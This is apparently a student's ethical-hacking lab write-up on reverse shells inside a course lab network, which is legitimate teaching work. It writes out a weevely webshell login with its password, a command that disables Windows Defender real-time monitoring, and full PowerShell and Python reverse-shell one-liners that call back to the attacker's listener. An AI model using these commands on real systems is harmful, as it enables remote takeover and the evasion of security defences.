# Deliverables
Deliverable 1:

![image](https://github.com/Berrym-tech/Ethical-Hacking-SEC-335/assets/71224774/c69ca4ea-46f8-40c8-9819-f491982dea48)

Deliverable 2:

![image](https://github.com/Berrym-tech/Ethical-Hacking-SEC-335/assets/71224774/ec3890d7-5906-4b73-9f94-7b42c685fa69)

Deliverable 3:

![image](https://github.com/Berrym-tech/Ethical-Hacking-SEC-335/assets/71224774/879a925c-d3aa-4263-ba47-75b1ce65b094)

Deliverable 4:

![image](https://github.com/Berrym-tech/Ethical-Hacking-SEC-335/assets/71224774/9341ac98-1c51-4740-be20-33ffc1b7dcbd)

# Steps
To start off, we first had to create a connection between our Kali box and a sec335-rocky box at 10.0.17.200. We did this by logging into the rocky computer using our cyber.local credentials and looking at our kali IP and starting a listening port on our kali computer using the command:

* nc -nlvp 4449

After this connection had been made we were able to run a wireshark capture to see what commands we ran. The wireshark capture of the TCP stream looks something similar to the photo below:

![image](https://github.com/Berrym-tech/Ethical-Hacking-SEC-335/assets/71224774/12839b00-92b8-4a94-bc4e-c9272465faed)

After this we moved onto pippin and leveraging an uploaded webshell to connect in a similar way. Once we know the webshell is on the target, we can run the command to get into the targets computer. We first start the connection with our computer using the first command shown below, then we connect using the second command:

* nc -nlvp 4449
* weevely http://10.0.5.25/upload/maxwell-weevely2.php B@seb@ll2o2o!

After this is done we go and move to our Windows 10 VM and try to make a connection between this and our Kali VM. Before we run anything we have to disable AV protection on the computer. We do this by running the command:

* Set-MpPreference -DisableRealtimeMonitoring $true

After this command has been run we run the next command to connect to our listening Kali VM.

* powershell -c "$client = New-Object System.Net.Sockets.TCPClient('10.0.17.78,4449); $stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"

Once this command has run, you go back to your Kali VM and there should be a stable connection made between the 2 VM's. As shown as below:

![image](https://github.com/Berrym-tech/Ethical-Hacking-SEC-335/assets/71224774/879a925c-d3aa-4263-ba47-75b1ce65b094)

After this is complete we tested a python3 command to make a connection between a linux vm that we knew about. For this I chose the Rocky VM we used for LAB 8.1 Weevely. You first have to login using your cyber.local credentials and after you login you need to start a listening connection on port 4449 on 1 of your Kali Terminals. Once this is running, use the kali terminal that you logged into the Rocky VM with and run the command shown below:

* python3 -c "import sys, socket, os, pty;s=socket.socket(socket.AF_INET, socket.SOCK_STREAM);s.connect(('10.0.17.78',4449));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn('/bin/bash');"

This command create a connection between the 2 Vm's as shown as below:

![image](https://github.com/Berrym-tech/Ethical-Hacking-SEC-335/assets/71224774/9341ac98-1c51-4740-be20-33ffc1b7dcbd)

# Reflection

Overall this was a difficult but enjoyable lab. The main parts that I struggled with were leveraging an uploaded webshell on pippin to run a similar command to connect back to a listener because for some reason I could not figure out the exact command to use at first. It took me a few trys to get a command that would connect me. From here the only other part I struggled with was the Python3 command because I am not to much of a fan of python and I am not good at python programming so it was a bit hard to find the exact command line I needed to connect to the Kali VM. 